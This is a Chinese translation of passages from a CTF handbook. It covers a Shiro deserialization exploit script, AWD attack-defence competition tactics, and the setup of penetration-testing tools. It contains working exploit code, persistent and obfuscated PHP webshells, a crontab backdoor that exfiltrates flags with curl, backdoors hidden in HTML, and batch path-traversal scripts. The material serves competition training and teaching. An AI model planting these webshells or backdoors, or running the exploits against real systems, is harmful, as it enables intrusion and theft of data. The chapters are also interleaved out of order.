然后使用 Shiro 内置的默认密钥对载荷进行 AES 加密，如下所示。

```python
import os
import re
import base64
import uuid
import subprocess
import requests
from Crypto.Cipher import AES

JAR_FILE = 'Location of local ysoserial tool'

def poc(url, rce_command):
    if '://' not in url:
        target = 'https://%s' % url if ':443' in url else 'http://%s' % url
    else:
        target = url
    try:
        payload = generator(rce_command, JAR_FILE)
        print payload.decode()
        r = requests.get(target, cookies={'rememberMe': payload.decode()}, timeout=10)
        print r.text
    except Exception, e:
        pass
    return False

def generator(command, fp):
    if not os.path.exists(fp):
        raise Exception('jar file not found!')
    Popen = subprocess.Popen(['java', '-jar', fp, 'URLDNS', command],
                             stdout=subprocess.PIPE)
    BS = AES.block_size
    pad = lambda s: s + ((BS - len(s) % BS) * chr(BS - len(s) % BS)).encode()
    key = "kPH+bIxk5D2deZiIxcaaaA=="
    mode = AES.MODE_CBC
    iv = uuid.uuid4().bytes
    encryptor = AES.new(base64.b64decode(key), mode, iv)
    file_body = pad(Popen.stdout.read())
    base64_ciphertext = base64.b64encode(iv + encryptor.encrypt(file_body))
    return base64_ciphertext

if __name__ == '__main__':
    poc('http://localhost:8080/shiro', 'address of dns server')
```

运行利用程序，你将在 DNS 解析记录中看到请求记录，参见图 10.59 和 10.60。

![](img/506531_1_En_10_Fig59_HTML.png)

图 10.59

结果

![](img/506531_1_En_10_Fig60_HTML.png)

图 10.60

攻击代码（续）

#### 10.2.8.3 Java Web 漏洞利用总结

本节总结了 JDNI 注入和 `ysoserial` 的使用，在现实世界中，它们通常通过各种 Gadget 组合成完整的利用链。利用漏洞的最佳方式不是用现成的工具尝试，而是理解其工作原理，然后自己构建。只有“知其然，知其所以然”，你才不会局限于一个小模式。

## 10.3 总结

随着时间的推移，除了用 ASP 构建的网站外，现在还有用 PHP、Java、Go、Python 等语言构建的网站。由于篇幅限制，本章仅介绍了常见的 PHP 和 Java 代码审计。



# 11. AWD

与现实世界中的代码审计不同，CTF 竞赛中的代码审计挑战，其目的主要是为了发现诸如 IDOR、SQL 注入甚至 RCE 等漏洞。只有熟悉相关语言，参赛者才能在复杂的代码中发现漏洞，并在短时间内解决问题。

同时，一个美观的 IDE 环境往往能在代码审计过程中起到关键作用。

© 作者，经 Springer Nature Singapore Pte Ltd.独家许可，2022 Nu1L Team CTFers 手册 [`doi.org/10.1007/978-981-19-0336-6_11`](https://doi.org/10.1007/978-981-19-0336-6_11)

Nu1L Team^(1  )(1)Nu1L Team，中国上海

在本章中，我们将介绍 CTF 决赛中最常见的赛制，即攻防赛（AWD）。在 AWD 比赛中，通常有多个题目，每个题目对应一个游戏靶机（服务器），每个参赛队伍的游戏靶机具有相同的漏洞环境，各队选手通过漏洞获取其他队伍游戏靶机中的 flag 来得分，并通过修补自己靶机中的漏洞来避免被攻击。游戏靶机中的 flag 会在指定时间（一个回合）内更新。同时，主办方会在每一轮检查每个队伍的服务状态，并对服务异常的队伍进行扣分。

AWD 比赛考察参赛者发现和利用漏洞的速度、分析网络流量和修补漏洞的能力，以及自动化漏洞利用流程的能力。

由于 AWD 比赛技巧众多，本章将重点介绍 Web 题目，并分为四个部分：赛前准备、比赛技巧、流量分析和漏洞修补。为了不影响比赛的公平性，本章主要面向 AWD 比赛经验较少或没有经验的读者，分享一些基础的比赛经验。

## 11.1 赛前准备

AWD 比赛实际上非常考验参赛者发现和利用漏洞的速度，因此比赛正式开始前的时间至关重要，应做好以下准备。

1.  **探测 IP 范围**

    在 AWD 比赛中，一些主办方可能不会告知参赛者 IP 范围或各队的出口 IP，因此你可以在比赛开始前几分钟使用`Nmap`、`Routescan`或其他端口扫描工具扫描当前的 C 类网络，为自动化脚本做准备。

2.  **漏洞利用代码的积累**

    因为 AWD 比赛的 Web 题目往往贴近现实，它们通常是成型的 CMS 漏洞甚至是 CVE 漏洞。例如，一个 Web 题目可能是一个 Drupal 网站，除了一个明显的弱口令外，还存在一个 RCE 漏洞`CVE-2018-7600`。在某些 AWD 比赛中，参赛者可能被禁止访问互联网，因此如果你提前准备好了漏洞利用脚本，你将占据先机。

3.  **备份的重要性**

    比赛一开始，所有参赛者都应备份自己 Web 题目的源代码，但他们常常忽略另一个重要的备份——数据库备份。`mysqldump -u user -p choosedb > /tmp/db.sql` 为什么需要这样做？根据我的个人经验，在我参加的一次 AWD 比赛中，主办方通过一个普通用户登录来检查后台是否正常。由于没有备份，我不小心修改了这个用户的密码，导致服务被检查下线。结果，我不得不联系主办方以扣除一定分数为代价重置服务。

4.  **提前准备的脚本**

    1.  **Flag 自动提交脚本**

        主办方会提供一个 flag 提交 API 接口。因此，作为选手，最好根据主办方提供的信息提前编写一个提交 flag 的函数。

        ```python
        import requests
        import sys
        reload(sys)
        sys.setdefaultencoding("utf-8")
        def post_answer(flag):
            url = 'http://172.16.4.1/Common/submitAnswer'
            headers = {
                'Content-Type': r'application/x-www-form-urlencoded; charset=UTF-8',
                'X-Requested-With': 'XMLHttpRequest',
                'User-Agent': r'Mozilla/5.0 (Windows NT 6.1; WOW64; rv:45.0) Gecko/20100101 Firefox/45.0',
                'Referer': 'http://172.16.4.102/answer/index'
            }
            post_data = {
                'answer': flag,
                'token':'d16ba10b829f4cfae33de641b071ea8a'
            }
            re = requests.post(url = url, data = post_data, headers = headers)
            return re
        ```

        由于 AWD 比赛通常回合时间短且队伍众多，因此需要使用脚本进行自动提交。

    2.  **漏洞批量利用脚本**

        在 AWD 比赛中，通常会有十几支甚至几十支队伍，因为手动攻击太慢，所以自动化批量利用脚本很重要。这里我们以一个`Metinfo`任意文件读取漏洞为例，自动化的批量利用攻击脚本实际上只需要以下几行 Python 代码。

        ```python
        while 1:
            for i in range(105,106):
                try:
                    catflag = "http://192.168.1."+str(i)+"/include/thumb.php?dir=...././/ht./tp...././/...././/...././/...././/...././/...././/...././/flag"
                    checkflag = requests.get(url=catflag)
                    if checkflag.status_code==200:
                        print "**********************"
                        print checkflag.text
                        print str(i)
                        print "+++++++++++++++++++++"
                except Exception,e:
                    print str(i)+":"+"No"
        ```

        然后将其与自动化的 flag 提交脚本结合，就得到了一个完整的自动化攻击提交 flag 脚本，参见图 11.1。

        ![](img/506531_1_En_11_Fig1_HTML.png)

        图 11.1 Python 代码

        同时，在一些比赛中，主办方为了照顾一些技术较弱的选手并提升比赛的观赏性，常常会在网站根目录下预留一些后门，因此如果你提前准备了相应的利用脚本，就能抓住机会。

    3.  **流量捕获脚本**

        如果主办方不提供网络流量，如何捕获流量就变得很重要。GitHub 上有相当多的开源流量捕获脚本，这里我们推荐由 Nu1L Web 选手`wupco`开发的一个流量捕获平台，读者可以基于此平台进行进一步开发，GitHub 链接如下：[`​github.​com/​wupco/​weblogger`](https://github.com/wupco/weblogger)。

    4.  **混淆流量脚本**

        为了迷惑对手并增加流量分析的难度，参赛者可以提前准备一些混淆流量的脚本，最简单的方法是发送随机的 payload，当然，流量类型应该多样化，否则特征会被分析出来，其他队伍可以在他们的流量分析脚本中设置过滤规则。

## 11.2 AWD 技巧

### 11.2.1 如何快速反应

1.  **小文件通常可疑**

    由于 AWD 比赛参赛水平参差不齐，为了照顾大多数参赛者，主办方通常会设置一些简单的漏洞，除了后门，还可能是任意文件读取漏洞，例如下面这个。

    ```php
    <?php readfile($_GET['url']);? >
    ```

    如何找到这样的小文件至关重要。这里有一个命令可以快速找到行数最少的文件。

    ```bash
    find . / -name '*.php' | xargs wc -l | sort -u
    ```

2.  **清除 Webshell**



Web 挑战的作者很可能会放置一些不明显的 Web Shell，例如在嵌套目录中，可以使用一些自动化工具进行全局扫描。当然，也有一些不明显的 Shell 需要参赛者自行发现。例如，以下 Web Shell 很难被自动工具检测到，需要参赛者手动发现。

```php
<?php
$str="sesa";
$aa=str_shuffle($str).' rt';
@$aa($_GET[1]);
?>
```

## 11.2.1 移除持久化后门

一种常见的持久化 Web Shell 如下所示。

```php
<?php
ignore_user_abort(true);
set_time_limit(0);
$file = "link.html.php";
$shell = "<?php eval($_POST[\"14cb53571d2075b69b4ce89207f9e11b\"]);?>";
while (TRUE) {
    if (!file_exists($file)) {
        file_put_contents($file, $shell);
        unlink('xxx.php');
    }
    usleep(50);
}
?>
```

移除持久化 Web Shell 有两种常见方法。

1.  使用以下命令循环终止相应进程。

    ```bash
    ps aux | grep www-data |awk '{print $2}'|xargs kill
    ```

2.  创建一个与持久化 Web Shell 生成的文件同名的文件夹。例如，如果持久化 Web Shell 的名称是`1.php`，则使用命令`mkdir 1.php`。

## 11.2.2 如何优雅且持久地获取 Flag

AWD 比赛要求参赛者在每个时间点获取当前的 Flag，因此，持续且隐蔽地获取其他队伍的 Flag 成为首要任务。

1.  通过响应头

    例如，在一个始终被包含的文件（如`config.php`）中添加以下行。

    ```php
    Header('flag:'.file_get_contents('/tmp/flag'));
    ```

    然后访问服务的任何页面，即可从响应头中接收 Flag，如图 11.2 所示。

2.  通过比赛靶机提交

    有时，比赛靶机可以访问提交 Flag 的 API 接口，因此可以编写一个 crontab 后门来实现隐蔽提交，例如。

    ```bash
    */5 * * * * curl 172.19.1.2/flag/ -d 'flag=$(cat /tmp/flag)&token=Team token'
    ```

3.  包含文件

    恶意的 PHP 文件很容易被对手发现，因此最好将后门隐藏在 JavaScript 文件中，然后包含该 JavaScript 文件。例如，如果你添加一个`en.js`文件，其内容是一个后门，你可以直接在 PHP 文件中包含这个 JavaScript 文件来激活它。

    ![](img/506531_1_En_11_Fig2_HTML.png)

    图 11.2 通过响应头

4.  其他隐藏后门的方法

    在一些 404 页面或难以找到的地方（如登录页面），使用命令`echo \`cat /f*\``将 Flag 写入 HTML 标签（见图 11.3），然后访问一个不存在的页面或登录页面即可获取 Flag，如图 11.4 所示。

    ![](img/506531_1_En_11_Fig3_HTML.png)

    图 11.3 HTML 标签

    ![](img/506531_1_En_11_Fig4_HTML.png)

    图 11.4 获取 Flag

    你也可以使用 HTML 标签来隐藏后门。

    ```html
    <input type="hidden" name='<?php echo `cat /flag`;?>' value="Sign In" class="btn btn-primary">
    ```

    然后你可以使用正则表达式来提取 Flag。

5.  复制函数

    AWD 比赛的本质是获取 Flag，因此如果编写 Web Shell 过于明显，也可以使用文件操作。例如，你可以在`index.php`中添加以下语句。

    ```php
    copy('/flag','/var/www/html/.1.txt');
    ```

    然后访问`index.php`将在当前目录生成一个名为`.1.txt`的 Flag 文件。当然，为了防止被其他队伍访问，你可以在`index.php`或任何其他文件中添加以下语句。

    ```php
    if(isset($_GET['url'])) {
        unlink(.1.txt);
    }
    ```

    这样，在读取 Flag 内容后，可以立即通过 GET 请求删除`.1.txt`，以避免被其他参赛者发现和利用。

6.  异常后门

    在 AWD 比赛中，保持目标机器的权限也很重要。

    ```php
    <?php
    session_start();
    extract($_GET);
    if(preg_match('/[0-9]/',$_SESSION['PHPSESSID']))exit;
    if(preg_match('//|./',$_SESSION['PHPSESSID']))exit;
    include(ini_get("session.save_path")."/sess_".$_SESSION['PHPSESSID']);
    ?>
    ```

    这段代码片段乍一看可能并不危险，但仔细观察会发现，实际上可以控制会话文件，从而导致远程代码执行。

7.  不要为多个队伍使用相同的 Web Shell 密码

    在 AWD 比赛中，经常发生的情况是，当 A 队批量攻击所有参赛者时，没有随机化 Web Shell 文件名和密码，导致其他队伍（如 D 队）访问到 A 队的 Web Shell，从而允许 D 队使用 A 队的 Web Shell 攻击其他队伍，甚至设置自己的 Web Shell 来移除 A 队的 Web Shell。

    为了避免这种情况，我们在此提供一个更通用的解决方案。

    ```python
    url = 'http://10.10.10.'+str(i)+"/link.html.php"
    myshellpath = "testawdveneno@Nu1L"+str(i)
    passis = md5(myshellpath)
    data = {passis:'echo file_get_contents("/home/flag");'}
    a=requests.post(url=url,data=data)
    ```

    如你所见，在获得一个队伍的访问权限后，通过将 Shell 密码转换为不可逆的 MD5 值，可以防止自己的 Web Shell 被他人重复使用。

## 11.2.3 领先与落后

在 AWD 比赛中，你肯定会遇到领先和落后的情况。在此，我简要分享一些我的 AWD 比赛经验，希望能对读者有所帮助。

1.  NPC 的重要性

    大多数比赛都有一个 NPC 队伍，其 IP 通常是最后一个，用于让参赛者测试发现的漏洞，从而防止在比赛初期流量被其他参赛者捕获。NPC 之所以重要，原因有二：其一，在一些比赛中，NPC 队伍的 Flag 得分与普通队伍相同，且组织者很少关心 NPC 的服务是否正常运行，因此如果参赛者获得了 NPC 的 Web Shell，他就可以修复漏洞，从而独享 NPC 的 Flag 得分。其二，在获得“一血”后，如果直接攻击对手，其攻击载荷可能立即被捕获，从而错失优势。

2.  理解比赛规则，扩大优势

    这里的领先指的是微弱的领先。在 AWD 比赛中，主流的评分方法是零和模型，即攻击得分和服务异常得分平均分配。例如，如果 A 队仅略微领先 B 队，并且 A 队拥有 B 队的 Web Shell，那么除了正常的攻击 Flag 得分外，还应考虑服务异常得分。

3.  如何追赶

    参赛者在 AWD 比赛中的心态也很重要，因此在落后时不应放弃。过去的比赛中，有许多强队开局落后，后来反弹成为顶尖队伍。其次，由于 Web 挑战更容易捕获流量，我们可以及时分析流量，找到其他队伍的攻击载荷，从而进行反击。

    此外，如前所述，如果你在自己的服务器上发现了 Web Shell，除了立即移除它，还应记住，Web Shell 通常是由攻击队伍的自动化脚本设置的，这意味着其他受害队伍的服务器上也可能存在这个 Web Shell，路径和密码通常相同，因此你可以进一步利用这一点。

## 11.3 流量分析

1.  流量分析的重要性

    在 AWD 比赛中，如果你能获得某个挑战的“一血”，你通常可以成功攻击所有队伍，获得大量分数，并迅速与其他参赛者拉开差距。如果其他队伍率先获得“一血”并利用了所有队伍，那么快速分析流量、定位漏洞并进行修补和利用就变得至关重要。快速重放流量意味着你可以与获得“一血”的队伍共享分数，从而迅速提高得分。



# 12. 虚拟目标渗透测试

Nu1L Team，中国上海

在 CTF 线下赛中，针对虚拟目标的渗透测试出现得越来越频繁，形式也日益多样化。与 CTF 线上赛相比，渗透类题目的引入与 Web 类题目一样简单，它不要求参赛者了解底层系统原理或具备深厚的编程能力，而仅需利用现有漏洞、熟练使用各种工具以及拥有强大的学习能力。本章将从如何搭建顺畅的渗透环境入手，逐步讲解常见漏洞与利用方法、Windows 安全基础，并结合 CTF 竞赛中的案例，使读者对渗透测试有清晰的认识。

## 12.1 搭建渗透测试环境

成功渗透虚拟目标不能仅靠想象。你需要借助必要的工具，一步步完成渗透测试。本节将介绍渗透测试领域常用的软件，以及渗透测试环境的配置和基本使用方法。

### 12.1.1 在 Linux 上安装和使用 Metasploit

`Metasploit`是一款开源的安全漏洞检测工具和渗透测试框架，常用于测试系统的安全性。其灵活且可扩展的架构（见图 12.1）将多个模块整合在一起。它还集成了针对各种平台的常用漏洞利用程序和流行的`ShellCode`，并保持频繁更新。此外，使用`Ruby`开发的模板具有高度可扩展性，允许用户以较低的门槛开发和定制自己的漏洞利用脚本，从而提高渗透效率。

![图 12.1 Metasploit 的架构](img/506531_1_En_12_Fig1_HTML.png)

`Metasploit`由多个模块组成，其名称如下所列：

*   **辅助模块**：负责执行扫描、嗅探、指纹识别、信息收集等相关功能，以协助渗透。
*   **漏洞利用模块**：使攻击者能够利用系统、应用程序或服务中的安全漏洞，包括攻击者或安全研究人员设计和开发的、通过触发漏洞来破坏系统安全性的代码。
*   **载荷模块**：在目标系统被攻陷后，允许攻击者执行任意命令或执行特定代码以实现实际攻击功能的代码。
*   **后渗透模块**：用于在获得目标控制权后进行一系列后渗透攻击，例如获取敏感信息、提权和后门持久化。
*   **编码器模块**：用于规避防病毒软件、防火墙和其他防护措施。

## 11.4 修补漏洞

这里，我仅简要介绍一些修补 Web 漏洞的个人经验。

*   设置一些关键词 WAF，例如`load_file`，同时确保如果组织者允许使用 WAF，服务仍能正常工作。
*   对于一些 CMS，根据版本号或其他特征在网上找到原始文件，并与游戏机箱中的文件进行比较。
*   注意弱密码用户，这通常很重要。
*   依靠经验。在觉得函数有危险的地方直接使用`die()`函数。

## 11.5 总结

事实上，本章主要面向未参加过 AWD 比赛或在 AWD 比赛中经验较少的读者，因此内容相对基础。最后，我分享两个关于 AWD 比赛的思考。

### 11.5.1 通用防御措施

通用防御措施不仅让组织者头疼，对其他参赛者也不公平。有时费尽心思发现的漏洞可能因为这些防御措施而无法被利用，而这些防御措施几乎不费吹灰之力，因此许多队伍在比赛开始时选择使用通用防御措施。当然，组织者目前的检查机制也在不断完善，我相信终有一天会有一个非常愉快的 AWD 比赛环境。

### 11.5.2 突发情况

一些比赛中会出现意外情况，大多是由于参赛者测试组织者平台的安全性导致的，例如参赛者能够登录其他参赛者的账户或题目泄露。

在此，我们建议组织者必须提前测试自身平台的安全性，以确保比赛的公平公正；同时，我们希望参赛者在发现比赛平台漏洞时，能主动向组织者报告，而不是利用这些漏洞破坏比赛。

## 11.3 流量分析与重放

推荐的流量分析平台是 MaskRay 的`Pcap Search`（[`github.com/MaskRay/pcap-search`](https://github.com/MaskRay/pcap-search)）。`Pcap Search`平台使用先进的算法和数据结构对流量包进行索引，以实现更快的字符串匹配，并支持直接导出字符串形式的载荷，甚至是基于`zio`的`Python`脚本。

使用该平台后，一些选手发现它不能满足某些比赛的个人需求，因此他们将基于`zio`的脚本改为在当今 CTF 中更常用的基于`pwntools`的脚本，或者为该平台编写`Dockerfile`以便部署。其中一些修改可以在原始 GitHub 仓库的 fork 列表中找到。

当然，如果需要更多功能，例如自定义导出脚本或支持正则表达式（以便更快地匹配 flag 以找到有效的攻击流量），则需要自行开发。此外，提前编写一些脚本，通过`SCP`或`HTTP`自动下载组织者提供的流量也很重要。

### 11.3.1 如何快速定位有效攻击流量

要更快地重放流量或修补漏洞，需要我们从大量流量中快速定位有效的攻击流量。这里推荐两种定位有效攻击流量的方法。

1.  使用`Pcap Search`直接搜索一些特征，如 flag 关键词、flag 目录，并导出重放脚本进行测试。然而，经验丰富的攻击者往往会混淆攻击流量，以避免被这些关键词搜索到。
2.  更准确的方法是按连接拆分流量包，在本地运行服务以模拟服务环境，并将每个连接中接收到的内容发送到本地服务器，以确定本地服务器是否会崩溃（PWN 题）或本地服务器是否会直接获得 flag。

---

© 作者，经 Springer Nature Singapore Pte Ltd.独家许可，2022
Nu1L Team
*《CTFer 手册》*
[`doi.org/10.1007/978-981-19-0336-6_12`](https://doi.org/10.1007/978-981-19-0336-6_12)



安装 Metasploit 有几种方式：系统镜像安装、GitHub 源码安装以及官方脚本安装。这三种安装方式各有优缺点。系统镜像安装的优点是系统开箱即用，无需自行配置和安装依赖项，但更新不及时，因此漏洞利用模块并非最新。使用开发分支代码进行源码安装，漏洞利用模块能保持最新，缺点是需要手动安装依赖项和数据库，难度较大，因此不推荐新手使用。而 Metasploit 的官方安装脚本正是为了弥补前两种安装方式的不足而推出的，因此我们推荐在 Ubuntu 上使用官方源脚本进行安装。

首先，在 Ubuntu 中打开一个终端，输入以下命令。

```
sudo apt install curl && curl https://raw.githubusercontent.com/rapid7/metasploit-omnibus/master/config/templates/metasploit-framework-wrappers/msfupdate.erb> msfinstall && chmod 755msfinstall && . /msfinstall
```

再次输入密码，参见图 12.2。

![图 12.2 在 Ubuntu 上安装](img/506531_1_En_12_Fig2_HTML.png)

安装完成后，输入命令 `msfconsole`，系统会提示是否创建新数据库。输入 `yes` 后，数据库将被初始化，参见图 12.3。

![图 12.3 数据库将被初始化](img/506531_1_En_12_Fig3_HTML.png)

Metasploit 的实际使用需要结合上述模块。对目标发起攻击的一般流程是：扫描目标系统以发现可用漏洞；选择并配置一个漏洞利用模块；选择并配置一个适合目标系统的攻击载荷模块；然后执行攻击。

信息收集是渗透测试的第一步，也是最重要的一步，它贯穿整个渗透过程，主要目标是尽可能多地发现关于目标的信息。当然，收集的信息越多，渗透成功的几率就越高。下一节将介绍如何使用辅助模块进行端口扫描。

使用辅助模块执行端口扫描，扫描结果能让我们知道目标上哪些端口处于监听状态，然后根据对应端口确定服务，之后才能进行下一阶段的漏洞利用。

首先使用 `search` 命令搜索可用的端口扫描模块，可用的扫描器列表参见图 12.4。

![图 12.4 search 命令结果](img/506531_1_En_12_Fig4_HTML.png)

以 TCP 扫描模块为例。使用 `use` 命令选择模块，使用 `show options` 命令查看需要设置的参数，参见图 12.5。

![图 12.5 使用方法](img/506531_1_En_12_Fig5_HTML.png)

`set` 命令用于填写参数值，`unset` 命令用于删除参数值。`setg` 和 `unsetg` 命令用于设置或取消设置全局参数值。当需要为任何参数设置值时，强烈建议首先阅读其描述。图 12.6 显示了正在监听的端口列表。

![图 12.6 结果](img/506531_1_En_12_Fig6_HTML.png)

在扫描目标上运行的服务时，有大量基于服务的扫描模块可供选择，只需搜索 `scanner` 就能找到大量扫描模块。建议读者尝试不同的扫描模块，以了解其用法和功能。它们的使用方式大致相同，如图 12.7 所示。

![图 12.7 使用方法](img/506531_1_En_12_Fig7_HTML.png)

使用端口扫描模块探测的结果无法准确判断目标上运行的服务，因此也可以在 Metasploit 中使用 Nmap。实际上，你可以在 `msfconsole` 中输入命令 `nmap` 来使用 Nmap（应事先安装），参见图 12.8。

![图 12.8 Nmap](img/506531_1_En_12_Fig8_HTML.png)

此外，每个操作系统或应用程序都存在多种漏洞。尽管开发者能足够快地开发补丁并向用户提供更新，但由于各种原因，用户常常选择不及时更新，这可能导致目标在很长时间后仍然受到已经从 0day 漏洞演变为 Nday 漏洞的影响。在第 12.3 节中，我们将借助 Metasploit 结合几个常见且有效的系统漏洞进行解释和分析，让大家对这个内网渗透工具有更深入的了解。

### 12.1.2 在 Linux 上安装和使用 Nmap

Nmap（网络映射器）是一款功能强大的端口扫描软件，界面清晰简洁。它可以轻松扫描对应的端口服务，并推断目标的操作系统和版本，帮助渗透测试人员快速评估网络系统的安全性。

Nmap 的安装并不复杂，它支持跨平台和多种操作系统。我们在下文说明了如何安装 nmap，参见图 12.9。

![图 12.9 Nmap 的安装](img/506531_1_En_12_Fig9_HTML.png)

以上述方式安装的 Nmap 通常不是最新版本。如果想获取最新版本，可以从源代码编译，参考 [`nmap.org/book/inst-source.html`](http://nmap.org/book/inst-source.html)。

安装成功后，在终端输入命令 `nmap`，将输出 nmap 的简要用户手册，参见图 12.10。

![图 12.10 nmap 的简要用户手册](img/506531_1_En_12_Fig10_HTML.png)

Nmap 的基本用法如下。请注意，其部分参数可以组合使用。

1.  (1) 基本扫描命令：`nmap 192.168.1.1`

默认情况下，Nmap 使用 TCP SYN 扫描前 1000 个端口，并将结果（开放、关闭、被过滤）返回给用户，如图 12.11 所示。

![图 12.11 结果](img/506531_1_En_12_Fig11_HTML.png)

2.  (2) 主机发现命令：`nmap -sP -n 192.168.1.2/24 -T5 --open`

Nmap 将尽可能快地（参数 `-T5`）执行 ping 扫描（参数 `-sP`），并且不会尝试将 ip 地址解析回域名（参数 `-n`），将所有存活主机（使用参数 `--open`）返回给用户，参见图 12.12。

![图 12.12 结果](img/506531_1_En_12_Fig12_HTML.png)

3.  (3) 资产扫描命令：`nmap -sS -A --version-all 192.168.1.2/24 -T4 --open`

Nmap 使用 TCP SYN 扫描（参数 `-sS`），以稍高的速度（参数 `-T4`）扫描开放的服务、系统信息（参数 `-A`）以及该服务的详细信息（当设置参数 `--version-all` 时，能精确识别服务），并将存活主机（使用参数 `--open`）返回给用户。请注意，这通常需要较长时间。

4.  (4) 端口扫描命令：`nmap -sT -p80,443,8080 192.168.1.2/24 --open`



Nmap 首先使用 ping 扫描（参数 `-sT`），然后扫描指定端口（参数 `-p`）上的开放端口（参数 `--open`），参见图 12.13。
![](img/506531_1_En_12_Fig13_HTML.png)
图 12.13

结果

### 12.1.3 在 Linux 上安装和使用 Proxychains

Proxychains 是一个 Linux 代理工具，它允许任何应用程序通过代理连接到网络。它可以通过代理服务器代理 TCP 和 DNS 流量。它支持使用 HTTP、Socks4、Socks5 协议开发的代理服务器，并支持同时使用多个代理服务器。请注意，Proxychains 仅将来自指定应用程序的 TCP 连接转发到代理服务器，而不是所有应用程序。这里我们建议您使用 proxychains-ng，方法是在终端中输入以下命令。

```
apt-get install -y build-essential gcc g++ git automake make
git clone https://github.com/rofl0r/proxychains-ng.git
cd proxychains-ng
./configure --prefix=/usr/local
make && make install
cp ./src/proxychains.conf /etc/proxychains.conf
```

构建编译环境，参见图 12.14 和 12.15。
![](img/506531_1_En_12_Fig14_HTML.png)
图 12.14

构建编译环境

![](img/506531_1_En_12_Fig15_HTML.png)
图 12.15

构建编译环境

然后将代理服务器添加到配置文件的列表中，在终端中输入以下命令并进行修改。

```
sudo vi /etc/proxychains.conf
```

结果如图 12.16 所示。
![](img/506531_1_En_12_Fig16_HTML.png)
图 12.16

结果

要使用 `proxychains4`，您需要输入以下命令：

```
proxychains4 <要运行的命令>
```

例如，使用 Socks5 代理打开 Firefox。

```
proxychains4 firefox
```

如果您想使用 `proxychains4` 直接代理 Metasploit 的流量，您可以在配置文件中修改或添加本地白名单 `localnet 127.0.0.0/255.0.0.0`，然后使用 `proxychains4 msfconsole` 命令重启 Metasploit。

请注意，Metasploit 中的某些模块不使用这种方式设置的代理服务器，而是需要通过设置 `proxies` 参数来指定代理。

### 12.1.4 在 Linux 上安装和使用 Hydra

Hydra 是由 THC 开发的开源密码爆破工具，功能强大，支持破解以下协议的密码。

```
adam6500 asterisk cisco cisco-enable cvs ftp ftps http[s]-{head|get|post} http[s]-{get|post}-form http-proxy http-proxy-urlenum icq imap[s] irc ldap2[s] ldap3[-{cram|digest}md5][s] mssql
mysql nntp oracle-listener oracle-sid pcanywhere pcnfs pop3[s] postgres radmin2 rdp redis
rexec rlogin rpcap rsh rtsp s7-300 sip smb smtp[s] smtp-enum snmp socks5 ssh sshkey teamspeak
telnet[s] vmauthd vnc xmpp
```

在 Ubuntu 上的安装命令如下，参见图 12.17。

```
sudo apt-get install libssl-dev libssh-dev libidn11-dev libpcre3-dev libgtk2.0-dev
libmysqlclient-dev libpq-dev libsvn-dev
firebird-dev libmemcached-dev libgpg-error-dev
libgcrypt11-dev libgcrypt20-dev
git clone https://github.com/vanhauser-thc/thc-hydra
./configure
make
make install
```

![](img/506531_1_En_12_Fig17_HTML.png)
图 12.17

Ubuntu 上的安装命令

执行 `hydra` 命令默认会输出帮助参数的内容，参见图 12.18。
![](img/506531_1_En_12_Fig18_HTML.png)
图 12.18

使用方法

读者可以自行尝试查找如何使用此工具。

### 12.1.5 在 Windows 上安装 PentestBox

PentestBox 是一个适用于 Windows 操作系统的开源软件，类似于 Kali，可用于渗透测试环境，内置了常用的安全工具。目前，其网站 ([`​pentestbox.​org/​zh/​`](https://pentestbox.org/zh/)) 上有两个版本，一个不带 Metasploit，一个带 Metasploit，参见图 12.19，可以直接下载安装。
![](img/506531_1_En_12_Fig19_HTML.png)
图 12.19

Pentestbox 网站

### 12.1.6 在 Windows 上安装 Proxifier

Proxifier 是一个功能非常强大的 Socks5 客户端，它允许不支持代理的应用程序通过代理服务器强制访问网络，同时也支持多种操作系统平台和多种代理协议。其图形用户界面如图 12.20 所示，使用方法在此不再赘述。
![](img/506531_1_En_12_Fig20_HTML.png)
图 12.20

Proxifier 图形用户界面

## 12.2 端口转发与代理

在对虚拟目标进行渗透时，如果在目标网络中成功建立了一个立足点，就可以利用本地访问目标内部网络的开放服务端口（如端口 445、3389、端口 22 等）进行横向移动，因此需要灵活运用端口转发和代理技术。

与木马上线一样，端口转发和代理有两种模式：主动模式和被动模式。在主动模式下，服务器端监听一个端口，客户端主动访问它。在被动模式下，客户端先监听端口，然后等待服务器连接。由于网络限制，需要提前做出选择。

通常，服务器防火墙对入站流量限制更严格，但对出站流量限制相对较少，因此我们通常选择被动模式，这需要一个公网 IP 资源以允许服务器连接。

以下是以模拟实验的形式构建一个环境，在实验中，我们构建了一个多级路由，下级路由无法访问外部网络，如图 12.21 所示。这里使用 VMware 的虚拟网卡构建局域网。虚拟机镜像包括一个 Kali 和两个 Windows Server 2012。Kali 是外部网络机器。一台 Windows 主机承担端口转发功能，另一台需要是运行待转发服务的目标。
![](img/506531_1_En_12_Fig21_HTML.png)
图 12.21

环境

选择 Kali，在“虚拟机设置”对话框中选择“NAT”网络模式，并将 IP 地址分配为“192.168.40.145”，参见图 12.22。读者可能会被分配不同的 IP，这不影响实验。
![](img/506531_1_En_12_Fig22_HTML.png)
图 12.22

选择“NAT”网络模式

现在添加一个虚拟网卡，在 VMware 中选择“编辑 → 虚拟网络编辑器”菜单（参见图 12.23），添加一个网卡，并将其设置为“仅主机模式”。“子网地址”可以任意设置，例如 192.168.115.0，“DHCP”设置为“已启用”，参见图 12.24。
![](img/506531_1_En_12_Fig23_HTML.png)
图 12.23

操作步骤

![](img/506531_1_En_12_Fig24_HTML.png)
图 12.24

操作步骤

为了模拟内网环境，两台 Windows Server 2012 虚拟机的网卡都设置为 VMnet2，并为其中一台主机添加一个新的 NAT 模式虚拟网卡，使其能够与外部网络交互。图 12.25 显示了其中一台 Windows 主机的两个网卡设置。
![](img/506531_1_En_12_Fig25_HTML.png)
图 12.25

操作步骤

另一台设置为名为 VMnet 的单个网卡，如图 12.26 所示。然后关闭两台 Windows 机器的防火墙。
![](img/506531_1_En_12_Fig26_HTML.png)
图 12.26

操作步骤



至此，基础环境搭建完成，后续实验将使用上述环境。

### 12.2.1 端口转发

在渗透竞赛中，网络环境往往更为复杂，为了能在任何场景下顺利操作，参赛者需要精通端口转发的艺术。顾名思义，端口转发就是按需转发端口。只有通过端口转发，才能使经过多级路由后无法直接访问的主机变得可达。

能够执行端口转发的工具有很多，例如 `SSH`、`Lcx`、`Netsh`、`Socat`、`Earthworm`、`Frp`、`Ngrok`、`Termite`、`Venom` 等。其中，`Earthworm`、`Termite`、`Venom` 属于同一类工具，其特点是能够以节点方式管理多台主机，并支持跨平台，可用于快速搭建代理链。如果在渗透中熟练使用，可以节省大量时间。然而，由于某些原因，其作者已将这两款工具下架，无法从官方渠道下载。

这里我们重点介绍 `Venom` 和 `SSH`。

#### 1. Venom

